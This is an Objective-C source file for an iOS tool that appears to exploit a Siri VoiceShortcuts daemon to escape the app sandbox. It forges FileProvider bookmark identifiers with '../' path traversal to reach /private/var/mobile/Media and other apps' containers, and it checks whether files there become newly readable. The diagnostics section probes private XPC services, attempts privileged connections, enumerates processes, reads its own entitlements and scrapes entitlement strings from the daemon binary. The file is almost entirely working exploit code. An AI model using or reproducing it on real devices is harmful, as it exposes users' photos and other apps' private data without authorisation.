static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}

NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!gProxy || gConnDead) hd_connect();
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil, *carrierErr = nil;
    if (!FPCarrier(&carrier, &blob, &domain, &carrierErr))
        return @{ @"ok": @NO, @"error": [NSString stringWithFormat:@"no carrier: %@", carrierErr ?: @"?"] };

    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] &&
                      [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0);
    return result;
}

#pragma mark - diagnostics

extern mach_port_t bootstrap_port;
extern kern_return_t bootstrap_look_up2(mach_port_t bp, const char *service_name,
                                        mach_port_t *sp, pid_t target_pid,
                                        uint64_t flags, uint8_t type);

/// Establish a bare libxpc connection, SEND a message, and watch for the peer pid.
/// A bare connection does not spawn an on-demand daemon: launchd only starts it when
/// the first message is actually sent. Polling pid without sending therefore proved
/// nothing. This sends an empty dictionary and samples the peer for 8s so we can see
/// launchd spawn it, or spawn it and lose it, or never spawn it at all.
/// All libxpc symbols are marked unavailable on iOS (App Store rule, not a runtime
/// restriction), so they are resolved with dlsym instead of referenced directly.
typedef xpc_connection_t (*HDXPCreateMachFn)(const char *, dispatch_queue_t, uint64_t);
typedef pid_t (*HDXPGetPidFn)(xpc_connection_t);
typedef xpc_object_t (*HDXPCDictCreateFn)(const char **, xpc_object_t *, size_t);
typedef void (*HDXPCSendFn)(xpc_connection_t, xpc_object_t);
typedef void (*HDXPCReleaseFn)(xpc_object_t);

static NSString *XPCProbe(NSString *service, BOOL sendPing) {
    static HDXPCreateMachFn createFn;
    static HDXPGetPidFn pidFn;
    static HDXPCDictCreateFn dictFn;
    static HDXPCSendFn sendFn;
    static HDXPCReleaseFn releaseFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        createFn  = (HDXPCreateMachFn)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
        pidFn     = (HDXPGetPidFn)dlsym(RTLD_DEFAULT, "xpc_connection_get_pid");
        dictFn    = (HDXPCDictCreateFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_create");
        sendFn    = (HDXPCSendFn)dlsym(RTLD_DEFAULT, "xpc_connection_send_message");
        releaseFn = (HDXPCReleaseFn)dlsym(RTLD_DEFAULT, "xpc_release");
    });
    if (!createFn || !pidFn) return @"libxpc symbols missing";
    __block BOOL invalid = NO;
    xpc_connection_t c = createFn(service.UTF8String, NULL, 0);
    if (!c) return @"create returned NULL";
    xpc_connection_set_event_handler(c, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INVALID) invalid = YES;
    });
    xpc_connection_resume(c);
    BOOL sent = NO;
    if (sendPing && dictFn && sendFn) {
        xpc_object_t d = dictFn(NULL, NULL, 0);
        if (d) {
            sendFn(c, d);
            sent = YES;
            if (releaseFn) releaseFn(d);
        }
    }
    int64_t firstPid = -1, finalPid = -1;
    int invalidAt = -1;
    for (int i = 0; i < 60; i++) {            // 6s at 100ms
        pid_t p = pidFn(c);
        finalPid = p;
        if (p > 0 && firstPid < 0) firstPid = p;
        if (invalid) { invalidAt = i; break; }
        usleep(100 * 1000);
    }
    BOOL wasInvalid = invalid;   // snapshot before cancel: cancel itself can invalidate
    xpc_connection_cancel(c);
    return [NSString stringWithFormat:@"peer pid=%lld firstPid=%lld invalid=%d at=%.1fs sent=%d",
            finalPid, firstPid, wasInvalid ? 1 : 0, invalidAt < 0 ? 6.0 : invalidAt / 10.0,
            sent ? 1 : 0];
}

/// Resolve a bookmark of our own Documents folder on a fresh connection, with no
/// harness control call in front of it. This isolates the two ways the daemon can
/// kill a connection: rejecting the NSXPC handshake, or invalidating it because a
/// selector (the control) is not in its exported interface. options 0x1000 is
/// NSXPCConnectionPrivileged. useLocal picks our own protocol declaration instead
/// of the framework's — M7C10 falls back to that when the daemon rejects the real
/// interface's reply class set.
static NSString *ProbeResolveAttempt(BOOL useLocal, unsigned long options,
                                     NSString **evtOut, long *codeOut) {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                          NSUserDomainMask, YES) firstObject];
    NSData *bm = docs ? [[NSURL fileURLWithPath:docs] bookmarkDataWithOptions:0
                                             includingResourceValuesForKeys:nil
                                                              relativeToURL:nil error:NULL] : nil;
    if (!bm.length) return @"no local bookmark";
    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) return @"NSXPCConnection absent";
    id conn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                    withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                    withObject:@(options)];
    if (!conn) return @"create failed";
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = (!useLocal && real)
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    AllowWrapperClass(iface);
    [conn setRemoteObjectInterface:iface];
    __block NSString *evt = nil;
    __block long code = 0;
    [conn setInterruptionHandler:^{ evt = @"interrupted"; }];
    [conn setInvalidationHandler:^{ evt = @"invalidated"; }];
    [conn resume];
    id proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        code = (long)e.code;
        evt = [NSString stringWithFormat:@"proxy %@ %ld", e.domain, (long)e.code];
    }];
    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    BOOL ok = ResolveOnceTimeoutOnProxy(proxy, bm, &u, &sc, &err, 8);
    [conn invalidate];
    if (evtOut) *evtOut = evt;
    if (codeOut) *codeOut = code;
    if (ok)
        return [NSString stringWithFormat:@"token %luB url=%@", (unsigned long)sc.length, u ?: @"-"];
    return [NSString stringWithFormat:@"failed: %@ (evt=%@)", err ?: @"?", evt ?: @"-"];

}

/// Retry ladder from M7C10: real protocol, then a fresh connection after 150 ms if
/// the first died with 4097, then the local protocol declaration.
static NSString *ProbeWithRetry(unsigned long options) {
    NSString *evt = nil;
    long code = 0;
    NSString *r = ProbeResolveAttempt(NO, options, &evt, &code);
    if ([r hasPrefix:@"token"]) return [r stringByAppendingString:@" [real]"];
    if (code != 4097) return r;

    usleep(150 * 1000);
    evt = nil;
    code = 0;
    NSString *r2 = ProbeResolveAttempt(NO, options, &evt, &code);
    if ([r2 hasPrefix:@"token"]) return [r2 stringByAppendingString:@" [real, retry]"];

    evt = nil;
    code = 0;
    NSString *r3 = ProbeResolveAttempt(YES, options, &evt, &code);
    if ([r3 hasPrefix:@"token"]) return [r3 stringByAppendingString:@" [local protocol]"];
    return [NSString stringWithFormat:@"%@ | retry %@ | local %@", r, r2, r3];
}

static NSString *ProbeDirectResolve(void) { return ProbeWithRetry(0); }
static NSString *ProbePrivilegedConnect(void) { return ProbeWithRetry(0x1000); }

#pragma mark - process + signature introspection

/// libproc is private; resolve it at runtime. proc_listallpids returning >0 tells us
/// whether the daemon is actually alive, which NSXPC's "interrupted" cannot.
typedef int (*HDProcListAllPidsFn)(void *, int);
typedef int (*HDProcNameFn)(int, void *, uint32_t);

/// Raw result of the last proc_listallpids call so diagnostics can distinguish
/// "symbol missing" (INT_MIN) from "sandbox returned 0" (0) from an error (-1).
static int gProcRaw = INT_MIN;
static int gProcErrno = 0;

static NSArray<NSString *> *RunningDaemonNames(void) {
    static HDProcListAllPidsFn listFn;
    static HDProcNameFn nameFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        listFn = (HDProcListAllPidsFn)dlsym(RTLD_DEFAULT, "proc_listallpids");
        nameFn = (HDProcNameFn)dlsym(RTLD_DEFAULT, "proc_name");
    });
    if (!listFn || !nameFn) { gProcRaw = INT_MIN; return nil; }
    int cap = 4096;
    pid_t *pids = malloc(sizeof(pid_t) * (size_t)cap);
    if (!pids) return nil;
    int n = listFn(pids, cap * (int)sizeof(pid_t));
    gProcRaw = n;
    gProcErrno = errno;
    NSMutableArray *hits = [NSMutableArray array];
    for (int i = 0; i < n && i < cap; i++) {
        char name[64] = {0};
        if (nameFn(pids[i], name, sizeof(name)) <= 0) continue;
        NSString *s = [NSString stringWithUTF8String:name];
        if (s) [hits addObject:s];
    }
    free(pids);
    return hits;
}

/// proc_listallpids is denied to the app sandbox (raw=0/errno=1 on 27.x), but
/// proc_name(pid) is still answered for same-user processes on many builds. Scan a
/// pid range so the diagnostics can say whether siriactionsd is actually running
/// instead of "proc enumeration unavailable".
static NSString *ScanDaemonPids(void) {
    static HDProcNameFn nameFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ nameFn = (HDProcNameFn)dlsym(RTLD_DEFAULT, "proc_name"); });
    if (!nameFn) return @"proc_name unavailable";
    int named = 0;
    NSMutableArray<NSString *> *hits = [NSMutableArray array];
    for (pid_t p = 1; p < 4096; p++) {
        char buf[64] = {0};
        if (nameFn(p, buf, sizeof(buf)) <= 0) continue;
        named++;
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s && ([s containsString:@"siri"] || [s containsString:@"hortcut"] ||
                  [s containsString:@"Shortcuts"]))
            [hits addObject:[NSString stringWithFormat:@"%d:%@", p, s]];
    }
    return [NSString stringWithFormat:@"named=%d hits=%@", named,
            hits.count ? [hits componentsJoinedByString:@","] : @"none"];
}

/// Entitlements of our own process. If application-identifier is missing, the app was
/// installed with an ad-hoc signature and the daemon's audit-token check will reject it.
typedef void *(*HDSecTaskCreateSelfFn)(CFAllocatorRef);
typedef CFTypeRef (*HDSecTaskCopyEntFn)(void *, CFStringRef, CFErrorRef *);

static NSString *SelfEntitlement(NSString *key) {
    static HDSecTaskCreateSelfFn createFn;
    static HDSecTaskCopyEntFn copyFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        createFn = (HDSecTaskCreateSelfFn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
        copyFn = (HDSecTaskCopyEntFn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    });
    if (!createFn || !copyFn) return @"SecTask unavailable";
    void *task = createFn(NULL);
    if (!task) return @"no SecTask";
    CFTypeRef v = copyFn(task, (__bridge CFStringRef)key, NULL);
    NSString *out = v ? [NSString stringWithFormat:@"%@", (__bridge id)v] : @"(absent)";
    if (v) CFRelease(v);
    CFRelease(task);
    return out;
}

/// Pull printable strings out of the daemon binary that look like client entitlement
/// names, so a connection rejected on entitlement grounds can say which one.
static NSArray<NSString *> *DaemonEntitlementStrings(NSString *path) {
    NSData *d = [NSData dataWithContentsOfFile:path options:NSDataReadingMappedIfSafe error:NULL];
    if (!d.length) return nil;
    const uint8_t *b = d.bytes;
    NSUInteger n = d.length;
    NSMutableSet *set = [NSMutableSet set];
    NSUInteger start = 0;
    BOOL inRun = NO;
    for (NSUInteger i = 0; i <= n; i++) {
        BOOL printable = i < n && b[i] >= 32 && b[i] < 127;
        if (printable) {
            if (!inRun) { start = i; inRun = YES; }
            continue;
        }
        if (inRun) {
            NSUInteger len = i - start;
            if (len >= 8 && len <= 180) {
                NSString *s = [[NSString alloc] initWithBytes:b + start length:len
                                                     encoding:NSASCIIStringEncoding];
                BOOL interesting = [s containsString:@"allowFileBookmarks"] ||
                                   [s containsString:@"BookmarksAccess"] ||
                                   [s containsString:@"entitlement"] ||
                                   ([s hasPrefix:@"com.apple"] &&
                                    ([s containsString:@"shortcut"] || [s containsString:@"siri"] ||
                                     [s containsString:@"private"]));
                if (s && interesting) [set addObject:s];
            }
            inRun = NO;
            if (set.count > 60) break;
        }
    }
    return set.count ? [[set allObjects] sortedArrayUsingSelector:@selector(compare:)] : @[];
}

/// One-shot report of every precondition the grant routes depend on. The UI shows
/// these lines verbatim so a failure on a new iOS build says which step broke
/// instead of the generic "grant failed".
NSDictionary *hd_diag(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSDictionary *idn = hd_identity();
    [lines addObject:[NSString stringWithFormat:@"device %@ — iOS %@ (%@)",
                      idn[@"machine"], idn[@"os"], idn[@"build"]]];
    [lines addObject:[NSString stringWithFormat:@"bundle %@ — uid %@ pid %@",
                      idn[@"bundleID"], idn[@"uid"], idn[@"pid"]]];

    NSDictionary *c = hd_connect();
    [lines addObject:[NSString stringWithFormat:@"connect ok=%@ protocol=%@ control=%@ error=%@",
                      c[@"ok"], c[@"protocolReal"], c[@"control"] ?: @"-", c[@"error"] ?: @"-"]];
    [lines addObject:[NSString stringWithFormat:@"dlopen: %@", gLoadSummary ?: @"not attempted"]];
    [lines addObject:[NSString stringWithFormat:@"protocol: %@", ProtocolSummary()]];
    [lines addObject:[NSString stringWithFormat:@"direct resolve (no control): %@", ProbeDirectResolve()]];

    NSArray<NSString *> *events = nil;
    @synchronized (ConnEventsLock()) { events = gConnEvents ? [gConnEvents copy] : nil; }
    [lines addObject:[NSString stringWithFormat:@"connection events: %@",
                      events.count ? [events componentsJoinedByString:@" | "] : @"none"]];

    // Does launchd even know the name, and can this sandbox look it up?
    NSArray<NSString *> *services = @[
        @"com.apple.siri.VoiceShortcuts.xpc",
        @"com.apple.siri.voice-shortcuts.xpc",
        @"com.apple.shortcuts.VoiceShortcuts.xpc",
        @"com.apple.siriactionsd",
        @"com.apple.shortcutsd",
    ];
    for (NSString *svc in services) {
        mach_port_t port = MACH_PORT_NULL;
        kern_return_t kr = bootstrap_look_up2(bootstrap_port, svc.UTF8String, &port, 0, 0, 0);
        if (kr == KERN_SUCCESS && port != MACH_PORT_NULL)
            mach_port_deallocate(mach_task_self(), port);
        [lines addObject:[NSString stringWithFormat:@"mach lookup %@ — kr=%d%@",
                          svc, kr, kr == KERN_SUCCESS ? @" (visible)" : @" (denied/unknown)"]];
    }

    [lines addObject:[NSString stringWithFormat:@"raw xpc %@ — %@",
                      @"com.apple.siri.VoiceShortcuts.xpc",
                      XPCProbe(@"com.apple.siri.VoiceShortcuts.xpc", YES)]];
    [lines addObject:[NSString stringWithFormat:@"raw xpc %@ — %@",
                      @"com.apple.siriactionsd.xpc",
                      XPCProbe(@"com.apple.siriactionsd.xpc", YES)]];
    [lines addObject:[NSString stringWithFormat:@"raw xpc %@ (control) — %@",
                      @"com.apple.cfprefsd.xpc.daemon",
                      XPCProbe(@"com.apple.cfprefsd.xpc.daemon", YES)]];
    // If a raw ping woke the daemon, a fresh NSXPC connection should now answer.
    NSDictionary *c2 = hd_connect();
    [lines addObject:[NSString stringWithFormat:@"reconnect after probes: ok=%@ control=%@ error=%@",
                      c2[@"ok"], c2[@"control"] ?: @"-", c2[@"error"] ?: @"-"]];
    [lines addObject:[NSString stringWithFormat:@"privileged connect: %@", ProbePrivilegedConnect()]];

    // Names exactly as the daemon's launchd jobs declare them.
    NSArray<NSString *> *plists = @[
        @"/System/Library/LaunchDaemons/com.apple.siriactionsd.plist",
        @"/System/Library/LaunchDaemons/com.apple.shortcutsd.plist",
    ];
    NSString *daemonPath = nil;
    for (NSString *pl in plists) {
        NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:pl];
        if (!d) { [lines addObject:[NSString stringWithFormat:@"plist %@ — unreadable", pl]]; continue; }
        NSArray *mach = [(d[@"MachServices"] ?: @{}) allKeys];
        [lines addObject:[NSString stringWithFormat:@"plist %@ — program=%@ MachServices=%@",
                          [pl lastPathComponent], d[@"Program"] ?: d[@"BundleProgram"] ?: @"-",
                          mach.count ? [mach componentsJoinedByString:@","] : @"none"]];
        NSArray *args = d[@"ProgramArguments"];
        [lines addObject:[NSString stringWithFormat:@"plist %@ — args=%@ RequireEntitlement=%@ UserName=%@",
                          [pl lastPathComponent],
                          args.count ? [args componentsJoinedByString:@" "] : @"-",
                          d[@"RequireEntitlement"] ?: @"-", d[@"UserName"] ?: @"-"]];
        // Every scalar key matters here: KeepAlive/RunAtLoad/LaunchOnlyOnce/
        // EnablePressuredExit/ThrottleInterval decide whether launchd will spawn the
        // daemon for a client at all, and MachServices entries can carry ResetAtClose.
        NSMutableArray<NSString *> *kv = [NSMutableArray array];
        for (NSString *k in [d.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
            id v = d[k];
            if ([k isEqualToString:@"MachServices"] && [v isKindOfClass:[NSDictionary class]]) {
                for (NSString *svc in [v allKeys]) {
                    id opts = v[svc];
                    if ([opts isKindOfClass:[NSDictionary class]] && [opts count])
                        [kv addObject:[NSString stringWithFormat:@"%@=%@", svc, opts]];
                    else
                        [kv addObject:svc];
                }
            } else if ([v isKindOfClass:[NSString class]] || [v isKindOfClass:[NSNumber class]]) {
                [kv addObject:[NSString stringWithFormat:@"%@=%@", k, v]];
            }
        }
        [lines addObject:[NSString stringWithFormat:@"plist keys %@ — %@",
                          [pl lastPathComponent], [kv componentsJoinedByString:@" "]]];
        if (!daemonPath) daemonPath = args.count ? args[0] : (d[@"Program"] ?: nil);
    }
    if (!daemonPath) daemonPath = @"/usr/libexec/siriactionsd";
    NSArray<NSString *> *entStrings = DaemonEntitlementStrings(daemonPath);
    if (!entStrings) {
        [lines addObject:[NSString stringWithFormat:@"daemon binary %@ — unreadable", daemonPath]];
    } else {
        NSUInteger show = MIN(entStrings.count, (NSUInteger)14);
        [lines addObject:[NSString stringWithFormat:@"daemon strings (%lu): %@",
                          (unsigned long)entStrings.count,
                          [[entStrings subarrayWithRange:NSMakeRange(0, show)]
                           componentsJoinedByString:@", "]]];
    }

    // Is the daemon running at all? sysctl is sandboxed on modern iOS; libproc usually
    // still answers and is the check that matters.
    NSArray<NSString *> *allProcs = RunningDaemonNames();
    if (allProcs) {
        NSMutableArray *hits = [NSMutableArray array];
        for (NSString *name in allProcs) {
            if ([name containsString:@"siri"] || [name containsString:@"hortcut"] ||
                [name isEqualToString:@"SpringBoard"])
                if (![hits containsObject:name]) [hits addObject:name];
        }
        [lines addObject:[NSString stringWithFormat:@"processes (%lu visible, raw=%d errno=%d): %@",
                          (unsigned long)allProcs.count, gProcRaw, gProcErrno,
                          hits.count ? [hits componentsJoinedByString:@","] : @"no siri/shortcut daemon"]];
    } else {
        [lines addObject:[NSString stringWithFormat:@"processes: libproc unavailable (raw=%d errno=%d)",
                          gProcRaw, gProcErrno]];
    }
    [lines addObject:[NSString stringWithFormat:@"pid scan: %@", ScanDaemonPids()]];

    // Signature of this app, as the daemon's audit token sees it.
    for (NSString *key in @[@"application-identifier", @"com.apple.developer.team-identifier",
                            @"get-task-allow", @"platform-application",
                            @"com.apple.private.security.no-sandbox"]) {
        [lines addObject:[NSString stringWithFormat:@"entitlement %@ = %@", key, SelfEntitlement(key)]];
    }

    NSString *carrierErr = nil;
    NSData *bm = nil;
    NSString *blob = nil, *dom = nil;
    BOOL carrierOK = FPCarrier(&bm, &blob, &dom, &carrierErr);
    if (carrierOK) {
        [lines addObject:[NSString stringWithFormat:@"carrier ok — blob %lu B, domain %@",
                          (unsigned long)blob.length, dom ?: @"-"]];
    } else {
        [lines addObject:[NSString stringWithFormat:@"carrier FAILED — %@", carrierErr ?: @"?"]];
    }

    NSDictionary *grant = hd_grant(@"/private/var/mobile/Library/Mobile Documents");
    [lines addObject:[NSString stringWithFormat:@"grant Mobile Documents ok=%@ stage=%@ error=%@",
                      grant[@"ok"], grant[@"stage"] ?: @"-", grant[@"error"] ?: @"-"]];

    NSArray<NSString *> *roots = @[
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Containers",
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Library",
        @"/private/var/mobile/Library/Mobile Documents",
        @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs",
    ];
    for (NSString *root in roots) {
        NSDictionary *st = hd_status(root);
        [lines addObject:[NSString stringWithFormat:@"stat %@ — exists=%@ readable=%@ writable=%@ errno=%@",
                          root, st[@"exists"], st[@"readable"], st[@"writable"], st[@"errnoValue"]]];
    }
    for (NSString *line in lines) L(@"diag: %@", line);
    return @{ @"ok": @YES, @"lines": lines, @"carrierOK": @(carrierOK) };
}


